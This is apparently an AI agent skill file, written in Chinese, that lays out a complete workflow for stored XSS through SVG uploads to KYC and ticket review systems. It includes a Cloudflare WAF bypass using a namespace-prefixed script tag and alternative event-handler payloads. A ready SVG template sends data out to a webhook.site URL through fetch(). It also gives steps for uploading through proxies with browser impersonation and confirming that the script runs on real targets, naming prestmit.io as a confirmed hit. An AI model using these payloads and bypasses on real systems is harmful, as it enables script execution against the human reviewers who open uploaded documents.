---
name: svg-stored-xss-waf-bypass
description: 当目标存在文件上传端点且疑似接受 image/svg+xml（证件/KYC/工单等人工审核流）时：用 <x:script xmlns:x="http://www.w3.org/1999/xhtml"> 命名空间前缀绕过按 <script 字面匹配的 WAF（Cloudflare 实测有效），构造 XML 合法（禁裸 & <）的执行载荷，并用本地 http.server + Playwright channel=chrome + webhook.site 三件套零成本闭环验证"浏览器直开即执行"。已在 prestmit.io KYC 实战命中（finding 997 high）。
---
# SVG 存储型 XSS 完整工作流（WAF 绕过 + XML 合法性 + 执行验证）

## 何时用
- 上传端点疑似/已确认接受 image/svg+xml（Laravel mimes 白名单缺失类）
- 落点为 S3/Spaces presigned URL，且人工审核员会"打开文档"（KYC/工单/举报附件）

## ① 载荷构造（三个铁律）
1. **WAF 绕过**：`<x:script xmlns:x="http://www.w3.org/1999/xhtml">` 前缀形式，不含 `<script` 字面量（CF WAF XSS 规则字面匹配实测放行）；备用事件形态：`<svg onload=...>`、`<image href=x onerror=...>`、`<animate onbegin=...>`（均无 script 标签）。
2. **XML 合法性**：SVG 是 XML，脚本内禁裸 `&`（query 分隔符用 `String.fromCharCode(38)` 拼）与裸 `<`；任一非法字符 → 整文档解析失败 → 所有 JS 静默不执行（症状：直开后 title 空）。
3. **双信号**：`document.title='PWNED'` 本地标记 + `fetch('https://webhook.site/<uuid>?sig=...')` 外带（简单 GET 无 CORS 预检，请求必达，响应被 CORS 挡不影响收件）。

模板：
```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/1999/xhtml" width="480" height="300">
<text x="20" y="150">normal looking document</text>
<x:script>
document.title='PWNED';
try{var a=String.fromCharCode(38);fetch('https://webhook.site/<uuid>?sig=svg'+a+'t='+encodeURIComponent(document.title))}catch(e){}
</x:script>
</svg>
```

## ② 本地预验证（不烧目标请求）
`python3 -m http.server 8777` + Playwright(channel="chrome") 逐变体 goto http://127.0.0.1:8777/x.svg → 读 page.title() + on("request") 抓 webhook fetch。五形态（x:script/标准 script/onload/onerror/onbegin）在 Chrome 直开下全执行；XML 坏的必不执行——本地先筛掉构造 bug。

## ③ 目标端闭环
1. curl_cffi impersonate=chrome + 代理上传（Content-Type: image/svg+xml，扩展名 .svg 保留）
2. 201 响应内取 presigned URL（注意签名通常仅 GET，HEAD 会 403 SignatureDoesNotMatch，别误判过期）
3. 立即浏览器 goto（900s 窗口）→ title 改 + webhook.site 收件（GET https://webhook.site/token/<uuid>/requests）双中即实锤
4. Content-Type 核对：GET 响应头必须 image/svg+xml（octet-stream 会变下载不执行）

## 坑点表
- 裸 & → XML 解析失败全部静默 → String.fromCharCode(38)
- HEAD presigned → 403 → 用 GET 判活
- CORS 报错 ≠ 失败 → 简单 GET 请求已送达，查 webhook 收件箱
- 评分/评论类文本字段送 URL → 常见 255 上限 + : / & 白名单拒绝（prestmit 实测），别浪费请求预算